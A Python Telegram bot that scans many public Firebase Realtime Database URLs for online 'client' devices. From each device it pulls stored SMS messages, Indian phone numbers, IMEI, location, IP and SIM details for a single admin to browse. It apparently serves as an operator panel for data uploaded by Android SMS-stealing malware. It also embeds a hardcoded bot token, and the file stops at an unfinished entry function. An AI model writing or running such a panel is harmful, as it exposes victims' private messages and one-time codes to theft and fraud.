"""
Firebase Multi-Source Device Monitor Bot
=========================================
• Multiple Firebase sources — add / remove / bulk-import via .txt
• Telegram bot (admin-access-gated) — only ADMIN_ID can use it
• Online Devices panel — only active/online devices shown across ALL firebases
• Per-device detail: name, model, phones, SIM info, all messages paginated
• One-click remove dead/zero-device Firebases
• Bulk add via .txt upload
• Hostable on Render as a web service (health server on PORT)

Install:
    pip install aiogram aiohttp

Env vars:
    BOT_TOKEN   — Telegram bot token
    ADMIN_ID    — your Telegram numeric user ID
    PORT        — (Render sets automatically, default 10000)
"""

import os
import re
import json
import time
import asyncio
import logging
import traceback
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from aiohttp import web as _web

from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart, Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

# ─────────────────────────────────────────────────────
# CONFIG  — set via Render environment variables
# ─────────────────────────────────────────────────────
BOT_TOKEN: str = os.getenv("BOT_TOKEN", "9064462182:AAE5_8HDX-zKAN_Ne4snzmcZ5EF4AOF4aYk")
ADMIN_ID:  int = int(os.getenv("ADMIN_ID", "8693300983"))

FB_LIST_FILE        = "fb_sources.json"
FB_REQUEST_TIMEOUT  = 15
FB_DEEP_SCAN_BYTES  = 6 * 1024 * 1024
FB_MSG_BYTES        = 4 * 1024 * 1024
FB_MSG_LIMIT        = 150
FB_RETRY_MAX        = 2
FB_RETRY_BACKOFF    = 1.5

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s",
)
log = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())

# ─────────────────────────────────────────────────────
# FSM
# ─────────────────────────────────────────────────────
class S(StatesGroup):
    WAIT_FB_URL = State()
    WAIT_FB_TXT = State()

# ─────────────────────────────────────────────────────
# FIREBASE LIST  — JSON on disk
# ─────────────────────────────────────────────────────
def _fb_load() -> List[Dict[str, Any]]:
    try:
        if os.path.exists(FB_LIST_FILE):
            with open(FB_LIST_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception:
        pass
    return []

def _fb_save(data: List[Dict[str, Any]]) -> None:
    with open(FB_LIST_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

def _fb_add(url: str) -> bool:
    url = _normalize(url)
    if not url:
        return False
    data = _fb_load()
    if any(x["url"] == url for x in data):
        return False
    data.append({"url": url, "added_at": int(time.time())})
    _fb_save(data)
    return True

def _fb_remove_idx(idx: int) -> bool:
    data = _fb_load()
    if 0 <= idx < len(data):
        data.pop(idx)
        _fb_save(data)
        return True
    return False

def _fb_remove_dead(dead_urls: List[str]) -> int:
    data = _fb_load()
    before = len(data)
    data = [x for x in data if x["url"] not in dead_urls]
    _fb_save(data)
    return before - len(data)

def _short(url: str) -> str:
    try:
        h = url.split("://", 1)[-1]
        return h.split(".", 1)[0][:20]
    except Exception:
        return url[:20]

def _normalize(url: str) -> Optional[str]:
    try:
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None

# ─────────────────────────────────────────────────────
# FIREBASE HTTP
# ─────────────────────────────────────────────────────
async def _fb_get(
    session: aiohttp.ClientSession,
    url: str,
    *,
    max_bytes: int = FB_DEEP_SCAN_BYTES,
    retries: int = FB_RETRY_MAX,
) -> Tuple[Any, str]:
    attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT)) as resp:
                if resp.status in (401, 403):
                    return None, "ACCESS_DENIED"
                if resp.status == 404:
                    return None, "NOT_FOUND"
                if resp.status >= 400:
                    if attempt <= retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, f"HTTP_{resp.status}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE"
                text = body.decode("utf-8", errors="ignore").strip()
                if not text or text == "null":
                    return None, "EMPTY"
                return json.loads(text), "OK"
        except asyncio.TimeoutError:
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT"
        except Exception as e:
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, f"ERR:{e}"
    return None, "RETRIES_EXHAUSTED"

def _ep(base: str, path: str = "", query: str = "") -> str:
    base = base.rstrip("/")
    p    = path.strip().strip("/")
    url  = f"{base}/.json" if not p else f"{base}/{p}/.json"
    if query:
        url += f"?{query.lstrip('?')}"
    return url

# ─────────────────────────────────────────────────────
# ONLINE DETECTION  (mirrors msh.py exactly)
# ─────────────────────────────────────────────────────
def _is_online(info: dict) -> bool:
    if not isinstance(info, dict):
        return False
    st = info.get("status")
    if st is True or st == 1:
        return True
    if isinstance(st, str) and st.strip().lower() in ("true", "online", "1", "active", "yes"):
        return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True:
        return True
    return False

# ─────────────────────────────────────────────────────
# DEVICE DATA EXTRACTORS
# ─────────────────────────────────────────────────────
def _device_name(info: dict, cid: str) -> str:
    if not isinstance(info, dict):
        return cid
    for k in ("modelName", "model", "deviceName", "name", "brand"):
        v = info.get(k)
        if v and str(v).strip() not in ("-", ""):
            return str(v).strip()
    return cid[:20]

_PHONE_RE = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b([6-9]\d{9})\b'),
]

def _phones_from_info(info: dict) -> List[str]:
    phones: List[str] = []
    if not isinstance(info, dict):
        return phones
    fields = [
        info.get("mobNo"), info.get("mob_no"), info.get("mobile"),
        info.get("phoneNumber"), info.get("phone"), info.get("number"),
        info.get("contact"), info.get("mobileNo"), info.get("mobileNumber"),
        info.get("msisdn"), info.get("sim1"), info.get("sim2"),
        info.get("sim1Number"), info.get("sim2Number"),
    ]
    for key in ("sim_info", "simInfo", "sims"):
        node = info.get(key)
        if isinstance(node, list):
            for item in node:
                if isinstance(item, dict):
                    for k in ("number", "phone", "mobile", "msisdn"):
                        if item.get(k):
                            fields.append(item[k])
        elif isinstance(node, dict):
            for item in node.values():
                if isinstance(item, dict):
                    for k in ("number", "phone", "mobile", "msisdn"):
                        if item.get(k):
                            fields.append(item[k])
    for raw in fields:
        if raw:
            d = re.sub(r"\D", "", str(raw))
            if len(d) == 12 and d.startswith("91"):
                d = d[2:]
            elif len(d) == 11 and d.startswith("0"):
                d = d[1:]
            if len(d) == 10 and d[0] in "6789" and d not in phones:
                phones.append(d)
    return phones

def _phones_from_messages(msgs: Any) -> List[str]:
    found: List[str] = []
    if not isinstance(msgs, dict):
        return found
    for msg in msgs.values():
        if not isinstance(msg, dict):
            continue
        text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        for pat in _PHONE_RE:
            for m in pat.findall(text):
                d = re.sub(r"\D", "", m)
                if len(d) == 12 and d.startswith("91"):
                    d = d[2:]
                if len(d) == 10 and d[0] in "6789" and d not in found:
                    found.append(d)
    return found

def _extract_device_meta(info: dict) -> Dict[str, str]:
    """Pull every useful field from device info node."""
    if not isinstance(info, dict):
        return {}
    meta = {}
    field_map = {
        "modelName":       "Model",
        "model":           "Model",
        "brand":           "Brand",
        "manufacturer":    "Manufacturer",
        "androidVersion":  "Android",
        "osVersion":       "OS Version",
        "deviceName":      "Device Name",
        "name":            "Name",
        "imei":            "IMEI",
        "imei1":           "IMEI 1",
        "imei2":           "IMEI 2",
        "serialNumber":    "Serial",
        "serial":          "Serial",
        "battery":         "Battery",
        "batteryLevel":    "Battery %",
        "latitude":        "Latitude",
        "longitude":       "Longitude",
        "location":        "Location",
        "ipAddress":       "IP",
        "ip":              "IP",
        "networkType":     "Network",
        "operator":        "Operator",
        "carrier":         "Carrier",
        "simOperator":     "SIM Operator",
        "country":         "Country",
        "locale":          "Locale",
        "language":        "Language",
        "timezone":        "Timezone",
        "lastSeen":        "Last Seen",
        "lastActive":      "Last Active",
        "appVersion":      "App Version",
        "packageName":     "Package",
    }
    for key, label in field_map.items():
        v = info.get(key)
        if v is not None and str(v).strip() not in ("", "-", "null", "None"):
            if label not in meta:
                meta[label] = str(v).strip()
    return meta

# ─────────────────────────────────────────────────────
# CORE SCAN
# ─────────────────────────────────────────────────────
async def scan_firebase(fb_url: str) -> Dict[str, dict]:
    """Returns {cid: {name, phones, messages, meta, raw_info}} for ONLINE devices only."""
    session = aiohttp.ClientSession()
    try:
        root_data, root_status = await _fb_get(session, _ep(fb_url), max_bytes=FB_DEEP_SCAN_BYTES)
        clients_data  = None
        messages_node: dict = {}

        if root_status == "OK" and isinstance(root_data, dict):
            clients_data  = root_data.get("clients") or root_data.get("devices")
            if not isinstance(clients_data, dict):
                clients_data = None
            m = root_data.get("messages")
            messages_node = m if isinstance(m, dict) else {}

        if clients_data is None:
            c_data, c_st = await _fb_get(session, _ep(fb_url, "clients"), max_bytes=FB_MSG_BYTES)
            if c_st == "OK" and isinstance(c_data, dict):
                clients_data = c_data
            else:
                return {}

        if not clients_data:
            return {}

        online = [(cid, info) for cid, info in clients_data.items()
                  if isinstance(info, dict) and _is_online(info)]

        async def _process(cid: str, info: dict) -> Tuple[str, dict]:
            name   = _device_name(info, cid)
            phones = _phones_from_info(info)
            meta   = _extract_device_meta(info)
            msgs: dict = {}

            # Messages from root cache first
            m_data = messages_node.get(cid) if messages_node else None
            if not isinstance(m_data, dict):
                q = f'orderBy="$key"&limitToLast={FB_MSG_LIMIT}'
                fetched, _ = await _fb_get(
                    session, _ep(fb_url, f"messages/{cid}", q),
                    max_bytes=FB_MSG_BYTES, retries=1,
                )
                if isinstance(fetched, dict):
                    m_data = fetched

            if isinstance(m_data, dict) and m_data:
                msgs = m_data
                for p in _phones_from_messages(m_data):
                    if p not in phones:
                        phones.append(p)

            # Wider fallback if still no phones
            if not phones:
                q2 = f'orderBy="$key"&limitToLast=250'
                fetched2, st2 = await _fb_get(
                    session, _ep(fb_url, f"messages/{cid}", q2),
                    max_bytes=FB_MSG_BYTES, retries=1,
                )
                if st2 == "OK" and isinstance(fetched2, dict):
                    msgs = fetched2
                    for p in _phones_from_messages(fetched2):
                        if p not in phones:
                            phones.append(p)

            return cid, {
                "name":     name,
                "phones":   phones,
                "messages": msgs,
                "meta":     meta,
                "raw_info": info,
            }

        sem = asyncio.Semaphore(15)

        async def _bounded(cid, info):
            async with sem:
                return await _process(cid, info)

        results = await asyncio.gather(
            *[asyncio.create_task(_bounded(cid, info)) for cid, info in online],
            return_exceptions=True,
        )

        out: Dict[str, dict] = {}
        for r in results:
            if isinstance(r, Exception):
                continue
            cid, payload = r
            out[cid] = payload
        return out

    except Exception as e:
        log.error(f"scan_firebase({fb_url}): {e}\n{traceback.format_exc()}")
        return {}
    finally:
        await session.close()

# ─────────────────────────────────────────────────────
# IN-MEMORY CACHE
#   _cache:     {fb_url: {cid: payload}}
#   _dead_urls: firebases that returned 0 online last scan
#   _dev_index: flat list of (fb_url, cid) for quick lookup by position
# ─────────────────────────────────────────────────────
_cache:     Dict[str, Dict[str, dict]] = {}
_dead_urls: List[str]                  = []
_dev_index: List[Tuple[str, str]]      = []   # [(fb_url, cid), ...]

def _rebuild_index() -> None:
    global _dev_index
    _dev_index = []
    for fb_url, devices in _cache.items():
        for cid in devices:
            _dev_index.append((fb_url, cid))

def _get_payload(fb_url: str, cid: str) -> Optional[dict]:
    return _cache.get(fb_url, {}).get(cid)

# ─────────────────────────────────────────────────────
# UI HELPERS
# ─────────────────────────────────────────────────────
BAR = "━━━━━━━━━━━━━━━━━━━━━━"

def _btn(text: str, cb: str) -> InlineKeyboardButton:
    return InlineKeyboardButton(text=text, callback_data=cb)

def kb_home() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices", "online"),   _btn("🔥 Firebases",  "fb_list")],
        [_btn("➕ Add Firebase",  "fb_add"),    _btn("📄 Bulk Add",   "fb_bulk")],
        [_btn("🗑 Remove Dead",   "fb_dead"),   _btn("📊 Status",     "status_cb")],
    ])

def kb_back(target: str = "home") -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home", target)]])

def kb_fb_list(data: List[Dict]) -> InlineKeyboardMarkup:
    rows = []
    for i, fb in enumerate(data):
        rows.append([
            _btn(f"🔥 {_short(fb['url'])}", f"fb_detail:{i}"),
            _btn("❌ Remove", f"fb_rm:{i}"),
        ])
    rows.append([_btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_detail(fb_idx: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Scan Now", f"fb_scan:{fb_idx}"), _btn("❌ Remove", f"fb_rm:{fb_idx}")],
        [_btn("🔙 Back", "fb_list"), _btn("🏠 Home", "home")],
    ])

def kb_online_list(devices: List[Tuple[str, str, dict]]) -> InlineKeyboardMarkup:
    """devices = [(fb_url, cid, payload)]"""
    rows = []
    for i, (fb_url, cid, payload) in enumerate(devices):
        name   = payload.get("name", cid[:12])
        phones = payload.get("phones", [])
        ph_str = f"+91{phones[0]}" if phones else "—"
        fb_lbl = _short(fb_url)
        rows.append([_btn(f"📱 {name}  |  {ph_str}  [{fb_lbl}]", f"dev_view:{i}")])
    rows.append([_btn("🔄 Refresh", "online"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_device_detail(dev_idx: int, has_msgs: bool) -> InlineKeyboardMarkup:
    rows = []
    if has_msgs:
        rows.append([_btn("💬 View Messages", f"msg_view:{dev_idx}:0")])
    rows.append([_btn("🔙 Online Devices", "online"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_msg_pages(dev_idx: int, page: int, total_pages: int) -> InlineKeyboardMarkup:
    nav = []
    if page > 0:
        nav.append(_btn("⬅️ Prev", f"msg_view:{dev_idx}:{page-1}"))
    if page < total_pages - 1:
        nav.append(_btn("Next ➡️", f"msg_view:{dev_idx}:{page+1}"))
    rows = []
    if nav:
        rows.append(nav)
    rows.append([_btn("🔙 Device", f"dev_view:{dev_idx}"), _btn("🏠 Home", "home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# ─────────────────────────────────────────────────────
# ADMIN GUARD
# ─────────────────────────────────────────────────────
def _is_admin(uid: int) -> bool:
    return uid == ADMIN_ID

async def _deny(c: types.CallbackQuery) -> None:
    await c.answer("⛔ Admin only.", show_alert=True)

async def _deny_msg(m: types.Message) -> None:
    await m.answer("⛔ Admin only.")

# ─────────────────────────────────────────────────────
# /start  +  home
# ─────────────────────────────────────────────────────
@dp.message(CommandStart())
async def h_start(m: types.Message) -> None:
    if not _is_admin(m.from_user.id):
        await _deny_msg(m); return
    await m.answer(
        f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>\n"
        "Monitor online devices across multiple Firebase sources.",
        reply_markup=kb_home(),
    )

@dp.callback_query(F.data == "home")
async def cb_home(c: types.CallbackQuery, state: FSMContext) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await state.clear()
    await c.answer()
    await c.message.edit_text(
        f"<b>🔥 Firebase Device Monitor</b>\n<code>{BAR}</code>\n"
        "Monitor online devices across multiple Firebase sources.",
        reply_markup=kb_home(),
    )

# ─────────────────────────────────────────────────────
# STATUS
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data == "status_cb")
async def cb_status(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    fbs = _fb_load()
    online_total = sum(len(v) for v in _cache.values())
    await c.message.edit_text(
        f"<b>📊 Status</b>\n<code>{BAR}</code>\n"
        f"🔥 Firebase sources: <b>{len(fbs)}</b>\n"
        f"📡 Online devices (cached): <b>{online_total}</b>\n"
        f"💀 Dead (last scan): <b>{len(_dead_urls)}</b>",
        reply_markup=kb_home(),
    )

@dp.message(Command("status"))
async def h_status(m: types.Message) -> None:
    if not _is_admin(m.from_user.id):
        await _deny_msg(m); return
    fbs = _fb_load()
    online_total = sum(len(v) for v in _cache.values())
    await m.answer(
        f"<b>📊 Status</b>\n<code>{BAR}</code>\n"
        f"🔥 Firebase sources: <b>{len(fbs)}</b>\n"
        f"📡 Online devices (cached): <b>{online_total}</b>\n"
        f"💀 Dead (last scan): <b>{len(_dead_urls)}</b>",
        reply_markup=kb_home(),
    )

# ─────────────────────────────────────────────────────
# ONLINE DEVICES — scan all, show only online
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data == "online")
async def cb_online(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    fbs = _fb_load()
    if not fbs:
        await c.message.edit_text(
            "No Firebase sources added yet. Use <b>Add Firebase</b>.",
            reply_markup=kb_home(),
        )
        return

    await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> Firebase source(s)…")

    global _cache, _dead_urls, _dev_index
    _dead_urls = []

    tasks = {fb["url"]: asyncio.create_task(scan_firebase(fb["url"])) for fb in fbs}
    done  = await asyncio.gather(*tasks.values(), return_exceptions=True)

    _cache = {}
    for fb_url, result in zip(tasks.keys(), done):
        if isinstance(result, Exception) or not isinstance(result, dict):
            _dead_urls.append(fb_url)
            continue
        if not result:
            _dead_urls.append(fb_url)
        else:
            _cache[fb_url] = result

    _rebuild_index()

    if not _dev_index:
        await c.message.edit_text(
            f"<b>📡 Online Devices</b>\n<code>{BAR}</code>\n"
            f"No online devices found across <b>{len(fbs)}</b> Firebase(s).\n\n"
            f"Dead/empty: <b>{len(_dead_urls)}</b>  — tap <b>Remove Dead</b> to clean up.",
            reply_markup=kb_home(),
        )
        return

    flat = [(fb_url, cid, _cache[fb_url][cid]) for fb_url, cid in _dev_index]
    await c.message.edit_text(
        f"<b>📡 Online Devices — {len(flat)} active</b>\n"
        f"<code>{BAR}</code>\n"
        f"Tap a device to see full info + messages.",
        reply_markup=kb_online_list(flat),
    )

# ─────────────────────────────────────────────────────
# DEVICE DETAIL  — full info panel
# dev_view:<dev_idx>
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("dev_view:"))
async def cb_dev_view(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()

    dev_idx = int(c.data.split(":")[1])
    if dev_idx >= len(_dev_index):
        await c.message.edit_text(
            "⚠️ Cache expired. Refresh Online Devices.", reply_markup=kb_home()
        ); return

    fb_url, cid = _dev_index[dev_idx]
    payload = _get_payload(fb_url, cid)
    if payload is None:
        await c.message.edit_text(
            "⚠️ Device not in cache. Refresh Online Devices.", reply_markup=kb_home()
        ); return

    name   = payload.get("name", cid)
    phones = payload.get("phones", [])
    meta   = payload.get("meta", {})
    msgs   = payload.get("messages", {})
    fb_lbl = _short(fb_url)

    lines = [
        f"<b>📱 {name}</b>",
        f"<code>{BAR}</code>",
        f"<b>Firebase:</b> <code>{fb_lbl}</code>",
        f"<b>Device ID:</b> <code>{cid}</code>",
        "",
    ]

    # Phone numbers
    if phones:
        lines.append("<b>📞 Phone Numbers:</b>")
        for p in phones:
            lines.append(f"  • <code>+91 {p[:5]} {p[5:]}</code>")
        lines.append("")

    # Device metadata
    if meta:
        lines.append("<b>🔧 Device Info:</b>")
        priority = ["Brand", "Model", "Manufacturer", "Android", "OS Version",
                    "IMEI", "IMEI 1", "IMEI 2", "Serial", "Battery", "Battery %",
                    "IP", "Network", "Operator", "Carrier", "SIM Operator",
                    "Country", "Locale", "Language", "Timezone",
                    "Latitude", "Longitude", "Location",
                    "App Version", "Package", "Last Seen", "Last Active"]
        shown = set()
        for lbl in priority:
            if lbl in meta:
                lines.append(f"  <b>{lbl}:</b> <code>{meta[lbl]}</code>")
                shown.add(lbl)
        # Any extra fields not in priority list
        for lbl, val in meta.items():
            if lbl not in shown:
                lines.append(f"  <b>{lbl}:</b> <code>{val}</code>")
        lines.append("")

    # Message summary
    msg_count = len(msgs)
    if msg_count:
        lines.append(f"<b>💬 Messages:</b> {msg_count} stored")
        # Preview latest 2
        sorted_msgs = sorted(msgs.items(), key=lambda x: x[0], reverse=True)
        for _, mdata in sorted_msgs[:2]:
            if isinstance(mdata, dict):
                body   = str(mdata.get("body") or mdata.get("message") or mdata.get("text") or "")
                sender = str(mdata.get("sender") or mdata.get("from") or "?")
                body   = body[:120] + ("…" if len(body) > 120 else "")
                lines.append(f"  <i>[{sender}]</i> {body}")
    else:
        lines.append("<b>💬 Messages:</b> none")

    await c.message.edit_text(
        "\n".join(lines),
        reply_markup=kb_device_detail(dev_idx, has_msgs=bool(msgs)),
    )

# ─────────────────────────────────────────────────────
# MESSAGES VIEW  — paginated
# msg_view:<dev_idx>:<page>
# ─────────────────────────────────────────────────────
PAGE_SIZE = 5

@dp.callback_query(F.data.startswith("msg_view:"))
async def cb_msg_view(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()

    parts   = c.data.split(":")
    dev_idx = int(parts[1])
    page    = int(parts[2])

    if dev_idx >= len(_dev_index):
        await c.message.edit_text("⚠️ Cache expired. Refresh Online Devices.", reply_markup=kb_home())
        return

    fb_url, cid = _dev_index[dev_idx]
    payload = _get_payload(fb_url, cid)
    if payload is None:
        await c.message.edit_text("⚠️ Device not in cache. Refresh Online Devices.", reply_markup=kb_home())
        return

    name   = payload.get("name", cid)
    phones = payload.get("phones", [])
    msgs   = payload.get("messages", {})

    ph_str = ", ".join(f"+91{p}" for p in phones) or "—"

    sorted_msgs = sorted(msgs.items(), key=lambda x: x[0], reverse=True)
    total_pages = max(1, (len(sorted_msgs) + PAGE_SIZE - 1) // PAGE_SIZE)
    page        = max(0, min(page, total_pages - 1))
    chunk       = sorted_msgs[page * PAGE_SIZE: (page + 1) * PAGE_SIZE]

    lines = [
        f"<b>💬 {name} — Messages</b>",
        f"<code>{BAR}</code>",
        f"<b>Phones:</b> {ph_str}",
        f"<b>Page {page+1}/{total_pages}</b>  ({len(sorted_msgs)} total)",
        "",
    ]

    for mid, mdata in chunk:
        if isinstance(mdata, dict):
            body   = str(mdata.get("body") or mdata.get("message") or mdata.get("text") or "—")
            sender = str(mdata.get("sender") or mdata.get("from") or "?")
            ts_raw = mdata.get("timestamp") or mdata.get("time") or mid
            try:
                ts_fmt = time.strftime("%d/%m %H:%M", time.localtime(int(str(ts_raw)[:10])))
            except Exception:
                ts_fmt = str(ts_raw)[:16]
        else:
            body   = str(mdata)
            sender = "?"
            ts_fmt = mid[:16]

        body = body[:300] + ("…" if len(body) > 300 else "")
        lines.append(f"<b>[{sender}]</b>  <i>{ts_fmt}</i>")
        lines.append(f"<code>{body}</code>")
        lines.append("")

    await c.message.edit_text(
        "\n".join(lines),
        reply_markup=kb_msg_pages(dev_idx, page, total_pages),
    )

# ─────────────────────────────────────────────────────
# FIREBASE LIST
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_list")
async def cb_fb_list(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    data = _fb_load()
    if not data:
        await c.message.edit_text("No Firebase sources added yet.", reply_markup=kb_home())
        return
    await c.message.edit_text(
        f"<b>🔥 Firebase Sources — {len(data)}</b>\n<code>{BAR}</code>",
        reply_markup=kb_fb_list(data),
    )

@dp.callback_query(F.data.startswith("fb_detail:"))
async def cb_fb_detail(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    idx  = int(c.data.split(":")[1])
    data = _fb_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    fb    = data[idx]
    added = time.strftime("%Y-%m-%d", time.localtime(fb.get("added_at", 0)))
    await c.message.edit_text(
        f"<b>🔥 {_short(fb['url'])}</b>\n<code>{BAR}</code>\n"
        f"<code>{fb['url']}</code>\n"
        f"Added: {added}",
        reply_markup=kb_fb_detail(idx),
    )

@dp.callback_query(F.data.startswith("fb_rm:"))
async def cb_fb_rm(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    idx  = int(c.data.split(":")[1])
    data = _fb_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    name = _short(data[idx]["url"])
    _fb_remove_idx(idx)
    await c.message.edit_text(f"✅ Removed <b>{name}</b>.", reply_markup=kb_home())

@dp.callback_query(F.data.startswith("fb_scan:"))
async def cb_fb_scan(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    idx  = int(c.data.split(":")[1])
    data = _fb_load()
    if idx >= len(data):
        await c.message.edit_text("Not found.", reply_markup=kb_back()); return
    fb_url = data[idx]["url"]
    await c.message.edit_text(f"⏳ Scanning <b>{_short(fb_url)}</b>…")

    result = await scan_firebase(fb_url)
    if not result:
        await c.message.edit_text(
            f"❌ <b>{_short(fb_url)}</b> — no online devices.",
            reply_markup=kb_fb_detail(idx),
        )
        return

    _cache[fb_url] = result
    _rebuild_index()

    lines = [f"<b>📡 {_short(fb_url)} — {len(result)} online</b>", f"<code>{BAR}</code>"]
    for cid, pl in result.items():
        phones = ", ".join(f"+91{p}" for p in pl["phones"]) or "—"
        lines.append(f"• <b>{pl['name']}</b>  |  {phones}")

    await c.message.edit_text("\n".join(lines), reply_markup=kb_fb_detail(idx))

# ─────────────────────────────────────────────────────
# ADD SINGLE FIREBASE
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_add")
async def cb_fb_add(c: types.CallbackQuery, state: FSMContext) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    await state.set_state(S.WAIT_FB_URL)
    await c.message.edit_text(
        "Send the Firebase RTDB URL.\n"
        "Example: <code>https://project-default-rtdb.firebaseio.com</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel", "home")]]),
    )

@dp.message(S.WAIT_FB_URL)
async def h_fb_url_input(m: types.Message, state: FSMContext) -> None:
    if not _is_admin(m.from_user.id):
        await _deny_msg(m); return
    url  = (m.text or "").strip()
    norm = _normalize(url)
    if norm is None:
        await m.answer("⚠️ Invalid Firebase URL. Send again or /start to cancel.")
        return
    if _fb_add(url):
        await state.clear()
        await m.answer(f"✅ Added <b>{_short(norm)}</b>.", reply_markup=kb_home())
    else:
        await state.clear()
        await m.answer(f"⚠️ Already exists: <b>{_short(norm)}</b>.", reply_markup=kb_home())

# ─────────────────────────────────────────────────────
# BULK ADD via .txt
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_bulk")
async def cb_fb_bulk(c: types.CallbackQuery, state: FSMContext) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    await state.set_state(S.WAIT_FB_TXT)
    await c.message.edit_text(
        "Upload a <b>.txt file</b> — one Firebase URL per line.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel", "home")]]),
    )

@dp.message(S.WAIT_FB_TXT)
async def h_fb_bulk_file(m: types.Message, state: FSMContext) -> None:
    if not _is_admin(m.from_user.id):
        await _deny_msg(m); return
    if not m.document:
        await m.answer("Please upload a .txt file. Try again or /start to cancel.")
        return
    await state.clear()
    file    = await bot.get_file(m.document.file_id)
    buf     = await bot.download_file(file.file_path)
    content = buf.read().decode("utf-8", errors="ignore")
    lines   = [l.strip() for l in content.splitlines() if l.strip()]
    added = skipped = invalid = 0
    for line in lines:
        if _normalize(line) is None:
            invalid += 1
            continue
        if _fb_add(line):
            added += 1
        else:
            skipped += 1
    await m.answer(
        f"<b>📄 Bulk Import</b>\n<code>{BAR}</code>\n"
        f"✅ Added:  <b>{added}</b>\n"
        f"⏭ Duplicate: <b>{skipped}</b>\n"
        f"❌ Invalid: <b>{invalid}</b>",
        reply_markup=kb_home(),
    )

# ─────────────────────────────────────────────────────
# REMOVE DEAD FIREBASES
# ─────────────────────────────────────────────────────
@dp.callback_query(F.data == "fb_dead")
async def cb_fb_dead(c: types.CallbackQuery) -> None:
    if not _is_admin(c.from_user.id):
        await _deny(c); return
    await c.answer()
    if not _dead_urls:
        await c.message.edit_text(
            "No dead Firebases tracked.\n\n"
            "Run <b>Online Devices</b> first — empty/unreachable sources get flagged automatically.",
            reply_markup=kb_home(),
        )
        return
    removed = _fb_remove_dead(_dead_urls)
    _dead_urls.clear()
    await c.message.edit_text(
        f"🗑 Removed <b>{removed}</b> dead Firebase source(s).",
        reply_markup=kb_home(),
    )

# ─────────────────────────────────────────────────────
# RENDER HEALTH SERVER
# ─────────────────────────────────────────────────────
async def _health(request: _web.Request) -> _web.Response:
    return _web.Response(text="ok")

async def _start_web() -> None:
    app = _web.Application()
    app.router.add_get("/",       _health)
    app.router.add_get("/health", _health)
    runner = _web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 10000))
    site = _web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info(f"Health server on :{port}")

# ─────────────────────────────────────────────────────
# ENTRY
# ─────────────────────────────────────────────────────
async def _main() -> None:
    log.info(f"Firebase Monitor Bot — admin={ADMIN_ID}")
    await bot.delete_webhook(drop_pending_updates=True)
    await dp.start_polling(bot)

async def _run_all() -> None:
